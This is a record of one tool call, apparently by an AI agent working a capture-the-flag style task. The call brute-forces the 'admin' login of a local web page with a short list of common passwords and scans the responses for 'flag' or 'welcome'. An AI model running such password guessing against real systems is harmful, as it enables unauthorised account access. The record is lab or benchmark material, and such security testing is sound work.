# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"form":{"password":"{{params(pw)}}","username":"admin"},"fuzztag":true,"include-code":"200,302","max-requests":8,"regexp-match":"flag|Flag|FLAG|welcome|Welcome|Invalid|invalid|error|Error","save-packet":false,"url":"http://127.0.0.1:32889/login.php","variables":{"pw":["admin","password","123456","admin123","root","letmein","xbow","qwerty"]}},"identifier":"login_bruteforce"}
```

